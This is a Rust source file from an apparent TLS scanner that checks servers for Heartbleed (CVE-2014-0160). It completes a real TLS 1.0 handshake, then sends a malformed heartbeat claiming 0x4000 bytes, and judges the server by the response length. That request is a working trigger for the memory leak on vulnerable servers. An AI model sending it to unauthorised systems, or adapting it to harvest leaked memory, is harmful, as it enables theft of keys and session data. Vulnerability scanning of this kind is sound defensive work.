// heart.rs — definitive Heartbleed check (CVE-2014-0160).
//
// Unlike the extension indicator in checks.rs, this completes a real
// TLS 1.0 handshake with an RSA key exchange (the premaster is encrypted
// under the server certificate key parsed from the wire), verifies the
// server Finished, and only then sends a malformed heartbeat request:
// payload_length claims 0x4000 bytes while the record carries a single
// payload byte. A vulnerable server echoes back claimed bytes copied from
// its memory buffer; a patched server bounds the copy to the bytes that
// actually arrived (or drops the connection).
//
// Verdicts:
//   * heartbeat response claiming more bytes than were sent -> Vulnerable
//   * heartbeat response bounded to the sent payload        -> Ok
//   * alert / closed connection on the malformed heartbeat  -> Ok
//   * no heartbeat extension negotiated                     -> Ok

use crate::ccs;
use crate::checks::Verdict;
use crate::crypto;
use crate::tls;
use anyhow::Result;
use std::time::Duration;
use tokio::io::AsyncWriteExt;
use tokio::net::TcpStream;

const CIPHER_RC4_SHA: u16 = 0x0005;
const SENT_PAYLOAD_LEN: usize = 1;
const CLAIMED_LEN: u16 = 0x4000;

pub async fn check(host: &str, port: u16, timeout: Duration, sni: &str) -> Verdict {
    match run(host, port, timeout, sni).await {
        Ok(v) => v,
        Err(e) => Verdict::Unknown(format!("heartbleed probe error: {}", e)),
    }
}

fn parse_messages(buf: &[u8]) -> Vec<(u8, Vec<u8>)> {
    let mut out = Vec::new();
    let mut p = 0usize;
    while p + 4 <= buf.len() {
        let mtype = buf[p];
        let mlen = ((buf[p + 1] as usize) << 16) | ((buf[p + 2] as usize) << 8) | buf[p + 3] as usize;
        if p + 4 + mlen > buf.len() {
            break;
        }
        out.push((mtype, buf[p + 4..p + 4 + mlen].to_vec()));
        p += 4 + mlen;
    }
    out
}

fn first_cert_der(cert_msg_body: &[u8]) -> Option<Vec<u8>> {
    if cert_msg_body.len() < 6 {
        return None;
    }
    let cert_len = ((cert_msg_body[3] as usize) << 16)
        | ((cert_msg_body[4] as usize) << 8)
        | cert_msg_body[5] as usize;
    let cert = cert_msg_body.get(6..6 + cert_len)?;
    Some(cert.to_vec())
}

async fn run(host: &str, port: u16, timeout: Duration, sni: &str) -> Result<Verdict> {
    let addr = format!("{}:{}", host, port);
    let mut stream = match tokio::time::timeout(timeout, TcpStream::connect(&addr)).await {
        Ok(Ok(s)) => s,
        Ok(Err(e)) => return Ok(Verdict::Unknown(format!("connect failed: {}", e))),
        Err(_) => return Ok(Verdict::Unknown("connect timeout".to_string())),
    };

    // ---- 1. ClientHello: TLS 1.0, RC4-SHA only, heartbeat offered ----
    let mut hello = tls::client_hello(0x0301, &[CIPHER_RC4_SHA], true, false, false, Some(sni));
    let client_random = ccs::pseudo_random(32);
    hello[11..43].copy_from_slice(&client_random);
    let client_hs = hello[5..].to_vec();
    stream.write_all(&hello).await?;

    // ---- 2. ServerHello + Certificate + ServerHelloDone ----
    let mut server_hs: Vec<u8> = Vec::new();
    let mut server_random: Option<[u8; 32]> = None;
    let mut cipher: u16 = 0;
    let mut heartbeat_ok = false;
    let mut negotiated_version: u16 = 0;
    let mut cert_der: Option<Vec<u8>> = None;
    loop {
        let (rtype, body) = match ccs::read_record(&mut stream, timeout).await? {
            Some(r) => r,
            None => return Ok(Verdict::Unknown("connection closed during handshake".to_string())),
        };
        if rtype == tls::REC_ALERT {
            let desc = body.get(1).copied().unwrap_or(0);
            return Ok(Verdict::Info(format!(
                "server aborted the handshake (alert {}); Heartbleed requires a negotiated heartbeat extension",
                tls::alert_name(desc)
            )));
        }
        if rtype != tls::REC_HANDSHAKE {
            continue;
        }
        server_hs.extend_from_slice(&body);
        for (mtype, mbody) in parse_messages(&server_hs) {
            match mtype {
                2 if mbody.len() >= 38 => {
                    negotiated_version = u16::from_be_bytes([mbody[0], mbody[1]]);
                    let mut r = [0u8; 32];
                    r.copy_from_slice(&mbody[2..34]);
                    server_random = Some(r);
                    let mut q = 34;
                    let sid = mbody[q] as usize;
                    q += 1 + sid;
                    if q + 1 < mbody.len() {
                        cipher = u16::from_be_bytes([mbody[q], mbody[q + 1]]);
                    }
                    q += 3;
                    if q + 2 <= mbody.len() {
                        let ext_len = u16::from_be_bytes([mbody[q], mbody[q + 1]]) as usize;
                        q += 2;
                        let end = (q + ext_len).min(mbody.len());
                        while q + 4 <= end {
                            let et = u16::from_be_bytes([mbody[q], mbody[q + 1]]);
                            let el = u16::from_be_bytes([mbody[q + 2], mbody[q + 3]]) as usize;
                            if et == 15 {
                                heartbeat_ok = true;
                            }
                            q += 4 + el;
                        }
                    }
                }
                11 => {
                    if cert_der.is_none() {
                        cert_der = first_cert_der(&mbody);
                    }
                }
                14 => {
                    // ServerHelloDone: fallthrough handled after loop below
                }
                _ => {}
            }
        }
        let done = parse_messages(&server_hs).iter().any(|(t, _)| *t == 14);
        if done {
            break;
        }
    }

    if !heartbeat_ok {
        return Ok(Verdict::Ok("heartbeat extension not negotiated".to_string()));
    }
    if negotiated_version != 0x0301 {
        return Ok(Verdict::Info(format!(
            "server negotiated TLS 0x{:04x}; the handshake probe implements TLS 1.0 only",
            negotiated_version
        )));
    }
    if cipher != CIPHER_RC4_SHA {
        return Ok(Verdict::Info(format!(
            "server chose cipher 0x{:04x}; the handshake probe implements RC4-SHA only",
            cipher
        )));
    }
    let server_random = match server_random {
        Some(r) => r,
        None => return Ok(Verdict::Unknown("no ServerHello received".to_string())),
    };
    let cert_der = match cert_der {
        Some(c) => c,
        None => return Ok(Verdict::Unknown("no certificate received".to_string())),
    };
    let pk = match crypto::parse_rsa_public_key(&cert_der) {
        Some(k) => k,
        None => return Ok(Verdict::Unknown("could not parse RSA key from server certificate".to_string())),
    };

    // ---- 3. ClientKeyExchange: premaster encrypted with the server key ----
    let mut premaster = vec![0x03u8, 0x01];
    premaster.extend_from_slice(&ccs::pseudo_random(46));
    let pad_seed = ccs::pseudo_random(64);
    let encrypted = match crypto::rsa_pkcs1_encrypt(&pk, &premaster, &pad_seed) {
        Some(c) => c,
        None => return Ok(Verdict::Unknown("RSA encryption of premaster failed".to_string())),
    };
    let mut cke = vec![16u8, 0, 0, 0];
    let l = encrypted.len();
    cke[1] = ((l >> 16) & 0xFF) as u8;
    cke[2] = ((l >> 8) & 0xFF) as u8;
    cke[3] = (l & 0xFF) as u8;
    cke.extend_from_slice(&encrypted);
    stream.write_all(&[0x16, 0x03, 0x01, (cke.len() >> 8) as u8, (cke.len() & 0xFF) as u8]).await?;
    stream.write_all(&cke).await?;

    // ---- 4. keys + client Finished ----
    let mut seed = Vec::with_capacity(64);
    seed.extend_from_slice(&client_random);
    seed.extend_from_slice(&server_random);
    let master = crypto::prf(&premaster, "master secret", &seed, 48);
    let mut kseed = Vec::with_capacity(64);
    kseed.extend_from_slice(&server_random);
    kseed.extend_from_slice(&client_random);
    let kb = crypto::prf(&master, "key expansion", &kseed, 72);
    let client_mac = kb[0..20].to_vec();
    let server_mac = kb[20..40].to_vec();
    let client_key = kb[40..56].to_vec();
    let server_key = kb[56..72].to_vec();

    let mut transcript = client_hs.clone();
    transcript.extend_from_slice(&server_hs);
    transcript.extend_from_slice(&cke);
    let mut th = Vec::with_capacity(36);
    th.extend_from_slice(&crypto::md5(&transcript));
    th.extend_from_slice(&crypto::sha1(&transcript));
    let verify = crypto::prf(&master, "client finished", &th, 12);
    let mut finished = vec![20u8, 0, 0, 12];
    finished.extend_from_slice(&verify);

    stream.write_all(&[0x14, 0x03, 0x01, 0x00, 0x01, 0x01]).await?;
    let mut iv = [0u8; 16];
    let rec = ccs::encrypt_record(CIPHER_RC4_SHA, &client_mac, &client_key, &mut iv, 22, &finished);
    stream.write_all(&rec).await?;

    // ---- 5. server CCS + Finished (decrypt and sanity-check) ----
    let mut server_finished_ok = false;
    for _ in 0..4 {
        let (rtype, body) = match ccs::read_record(&mut stream, timeout).await? {
            Some(r) => r,
            None => break,
        };
        if rtype == tls::REC_ALERT {
            let desc = body.get(1).copied().unwrap_or(0);
            return Ok(Verdict::Unknown(format!(
                "server aborted the handshake after ClientKeyExchange (alert {})",
                tls::alert_name(desc)
            )));
        }
        if rtype == 0x14 {
            continue; // server CCS
        }
        if rtype == tls::REC_HANDSHAKE {
            let mut payload = body.clone();
            let mut rc4 = crypto::Rc4::new(&server_key);
            rc4.apply(&mut payload);
            if payload.len() >= 16 + 20 && payload[0] == 20 {
                let mac_ok = {
                    let mut inp = Vec::with_capacity(13 + 16);
                    inp.extend_from_slice(&0u64.to_be_bytes());
                    inp.push(22);
                    inp.extend_from_slice(&0x0301u16.to_be_bytes());
                    inp.extend_from_slice(&16u16.to_be_bytes());
                    inp.extend_from_slice(&payload[..16]);
                    crypto::hmac_sha1(&server_mac, &inp).to_vec() == payload[16..36]
                };
                server_finished_ok = mac_ok;
            }
            break;
        }
    }
    if !server_finished_ok {
        return Ok(Verdict::Unknown(
            "handshake did not complete cleanly (server Finished missing/invalid); heartbeat test inconclusive".to_string(),
        ));
    }

    // ---- 6. malformed heartbeat request: claims 0x4000, carries 1 byte ----
    let mut hb = vec![0x18u8, 0x03, 0x01, 0, 0]; // record header; length filled in below
    let mut hb_body = vec![1u8]; // heartbeat_request
    hb_body.extend_from_slice(&CLAIMED_LEN.to_be_bytes());
    hb_body.push(b'A');
    hb_body.extend(std::iter::repeat(0u8).take(16)); // padding
    hb[3] = (hb_body.len() >> 8) as u8;
    hb[4] = (hb_body.len() & 0xFF) as u8;
    hb.extend_from_slice(&hb_body);
    if stream.write_all(&hb).await.is_err() {
        return Ok(Verdict::Ok("connection closed while sending the malformed heartbeat".to_string()));
    }

    // ---- 7. verdict from the heartbeat response length ----
    match ccs::read_record(&mut stream, timeout).await? {
        Some((24, body)) if body.len() >= 3 => {
            let claimed = u16::from_be_bytes([body[1], body[2]]) as usize;
            if claimed > SENT_PAYLOAD_LEN {
                Ok(Verdict::Vulnerable(format!(
                    "malformed heartbeat echoed {} claimed bytes for a {}-byte payload{} (Heartbleed memory disclosure)",
                    claimed,
                    SENT_PAYLOAD_LEN,
                    if body.len() > 3 + SENT_PAYLOAD_LEN { format!("; {} record bytes returned", body.len() - 3) } else { String::new() }
                )))
            } else {
                Ok(Verdict::Ok(format!(
                    "heartbeat response correctly bounded to {} byte(s) (patched behaviour)",
                    claimed
                )))
            }
        }
        Some((rtype, body)) if rtype == tls::REC_ALERT => {
            let desc = body.get(1).copied().unwrap_or(0);
            Ok(Verdict::Ok(format!(
                "server rejected the malformed heartbeat (alert {})",
                tls::alert_name(desc)
            )))
        }
        Some((rtype, _)) => Ok(Verdict::Unknown(format!(
            "unexpected record type {} after heartbeat request",
            rtype
        ))),
        None => Ok(Verdict::Ok(
            "no heartbeat response (connection closed): no memory disclosure observed".to_string(),
        )),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn cert_list_parsing() {
        // cert message body: total(3) certlen(3) cert...
        let cert = [0x30, 0x03, 0x02, 0x01, 0x05];
        let mut body = vec![0u8, 0, 0, 0, 0, 0];
        body[2] = cert.len() as u8;
        body[5] = cert.len() as u8;
        body.extend_from_slice(&cert);
        assert_eq!(first_cert_der(&body).unwrap(), cert);
        assert!(first_cert_der(&[1, 2]).is_none());
    }

    #[test]
    fn message_parsing() {
        let msgs = parse_messages(&[14, 0, 0, 0, 2, 0, 0, 1, 42]);
        assert_eq!(msgs.len(), 2);
        assert_eq!(msgs[0].0, 14);
        assert_eq!(msgs[1].1, vec![42]);
        assert!(parse_messages(&[2, 0, 0, 9, 1]).is_empty());
    }
}
